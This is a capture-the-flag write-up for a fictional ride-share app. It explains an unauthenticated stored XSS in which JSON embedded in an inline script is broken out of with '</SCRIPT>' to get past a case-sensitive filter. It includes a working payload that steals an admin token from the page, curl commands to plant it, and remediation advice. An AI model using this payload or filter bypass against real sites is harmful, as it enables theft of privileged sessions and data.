# Writeup: GoByTheVibe

`GoByTheVibe` is a ride-share app that matches riders and drivers by
musical "vibe." Anyone can leave a public, unauthenticated **Vibe Note**
for a trip via `POST /api/vibe`. A FleetOps admin bot periodically signs
in and reviews flagged trips through `/admin/trip/:id/analytics`, a page
that draws a small mood chart from every vibe note attached to that trip.

The analytics page builds its chart data like this (`challenge/server.js`):

```js
const notesJson = JSON.stringify(notesForTrip); // not escaped for <script> context
...
<script>
  const vibeData = ${notesJson};
  drawMoodChart(document.getElementById('moodChart'), vibeData);
</script>
```

`JSON.stringify()` guarantees *valid JSON* — it does **not** guarantee the
result is safe to embed inside an HTML `<script>` element. A browser's HTML
parser looks for the literal byte sequence `</script>` to end a script
block *before* any JavaScript is evaluated. If any field in `notesForTrip`
contains `</script>`, the tag is closed early and everything that follows,
up to the attacker's own closing tag, is parsed as new markup — including a
brand-new `<script>` element that the browser will happily execute.

Because the submission endpoint (`/api/vibe`) requires no authentication,
an unauthenticated attacker can plant a payload that will later execute
inside the FleetOps admin's authenticated browser session — a classic
unauthenticated stored XSS with a privileged victim (the same bug class as
`CVE-2026-2472` in the Vertex AI Python SDK's `_genai/_evals_visualization.py`,
which interpolates raw evaluation JSON into an inline `<script>` block the
same way).

The endpoint does run submitted text through a filter before storing it:

```js
function scrub(str) {
  return String(str).split('</script>').join('');
}
```

This is a case-sensitive, literal string match. The HTML tokenizer that
actually closes a `<script>` element matches the end-tag name
case-insensitively (per the WHATWG HTML parsing spec), so `</SCRIPT>`,
`</Script>`, etc. all close a script block in every real browser even
though they sail straight through `scrub()` untouched.

## Step 1 — Recon

```bash
curl {{server-url}}/api/trips
```

```json
[
  {"id":"trp_104","route":"Docklands -> Riverside Market","driver":"Nia"},
  {"id":"trp_207","route":"Old Town -> Skybridge Terminal","driver":"Marcus"},
  {"id":"trp_318","route":"Harbor View -> Central Station","driver":"Priya"}
]
```

`/vibe-wall` shows that notes are HTML-escaped there — that page is safe.
The interesting sink is the *admin-only* analytics page, which we can't
view directly, but a FleetOps bot reviews every trip roughly every 20
seconds (visible in spirit from the "flagged trips" framing in `contents.md`
and confirmed by the fact the dashboard renders "live" chart data).

## Step 2 — Craft the breakout payload (and bypass the filter)

The admin nav bar on every FleetOps page renders the sensitive token in an
element with a stable id:

```html
<span id="ops-token">flag{...}</span>
```

A first attempt with lowercase `</script>` gets silently neutered by
`scrub()` — the stored note comes back missing every `</script>` substring,
so it never breaks out. Switching the end tags to a different case
(`</SCRIPT>`) survives the filter untouched and still closes the tag in a
real browser:

```js
</SCRIPT><script>
fetch('/api/vibe', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    tripId: 'trp_104',
    displayName: 'exfil',
    note: (document.getElementById('ops-token') || {}).textContent || 'no-token-found',
    moodTags: [],
    songTitle: 'pwn'
  })
});
</SCRIPT>
```

**Use single quotes, not double quotes, inside the payload.** The server
also runs `notesForTrip` through `JSON.stringify()` to build `vibeData`.
That stringify step escapes any `"` your payload contains into `\"`. The
HTML tokenizer that splits your injected `<script>` out doesn't know or
care about JSON — it just sees raw bytes — so those stray `\"` sequences
land inside your new script's literal text as an invalid token and it
fails with a `SyntaxError` before `fetch()` ever runs. `JSON.stringify()`
never touches `'`, so writing the payload entirely with single-quoted
strings survives untouched.

This breaks out of the `const vibeData = [...]` assignment, runs in the
FleetOps analyst's session when the bot loads the analytics page, reads the
flag straight out of the DOM, and POSTs it right back through the same
*public, unauthenticated* `/api/vibe` endpoint — self-exfiltration, no
external listener required.

## Step 3 — Submit it

Write the JSON body to a file rather than fighting shell quoting (the
payload contains lots of nested `'`/`"` characters):

```bash
cat > payload.json <<'EOF'
{
  "tripId": "trp_104",
  "displayName": "rider42",
  "note": "</SCRIPT><script>fetch('/api/vibe',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({tripId:'trp_104',displayName:'exfil',note:(document.getElementById('ops-token')||{}).textContent||'no-token-found',moodTags:[],songTitle:'pwn'})});</SCRIPT>",
  "moodTags": ["chill"],
  "songTitle": "Blinding Lights"
}
EOF

curl -s -X POST {{server-url}}/api/vibe \
  -H 'Content-Type: application/json' \
  --data-binary @payload.json
```

## Step 4 — Wait for the bot, then read it back

Within ~20–30 seconds the FleetOps bot loads `/admin/trip/trp_104/analytics`,
the injected script fires with the admin's session, and it posts a new note
back to trip `trp_104` with `displayName: "exfil"` containing the flag:

```bash
curl -s '{{server-url}}/api/vibe?tripId=trp_104' | jq '.[] | select(.displayName=="exfil")'
```

```json
{
  "tripId": "trp_104",
  "displayName": "exfil",
  "note": "flag{c7a1f92e6b4d0917}",
  "moodTags": [],
  "songTitle": "pwn",
  "ts": 1234567890123
}
```

Or just open `{{server-url}}/vibe-wall` in a browser and read the "exfil"
card — the flag arrives as plain escaped text, so it's safe to display
there.

## Root cause & fix

- **Root cause:** attacker-controlled data is serialized with
  `JSON.stringify()` and interpolated directly into an inline `<script>`
  block. `JSON.stringify()` escapes for *JSON* validity, not for *HTML
  script-context* safety, so `</script>` in the data breaks out.
- **Secondary flaw:** the app tries to compensate with a blocklist
  (`scrub()`) that strips the literal, lowercase string `</script>`. Server
  logic and the HTML tokenizer disagree on what an "end tag" looks like —
  the tokenizer is case-insensitive — so any blocklist approach here is
  fundamentally unsound, not just incomplete.
- **Payload gotcha (not a server bug, just sharp edges of the technique):**
  the same `JSON.stringify()` call that fails to escape `</script>` *does*
  escape any `"` in your payload into `\"`. Since the HTML tokenizer splits
  your injected script out at the raw-byte level with no awareness of that
  JSON escaping, a payload written with double-quoted JS strings ends up
  containing stray `\"` sequences and throws a `SyntaxError` before it can
  run. Writing the payload with single-quoted strings avoids this entirely.
- **Fix:** escape the forward slash (or the whole `</script>` sequence)
  before embedding JSON in a script tag, e.g.
  `JSON.stringify(data).replace(/</g, '\\u003c')`, or avoid inline data
  entirely by serving the JSON from a separate `application/json` endpoint
  and `fetch()`-ing it client-side. Don't try to blocklist HTML
  metacharacters case-sensitively — escape for the destination context
  instead.
- **Defense in depth:** add a `Content-Security-Policy` that disallows
  inline scripts (`script-src 'self'`), which would have stopped the
  injected `<script>` from executing even with the escaping bug present.
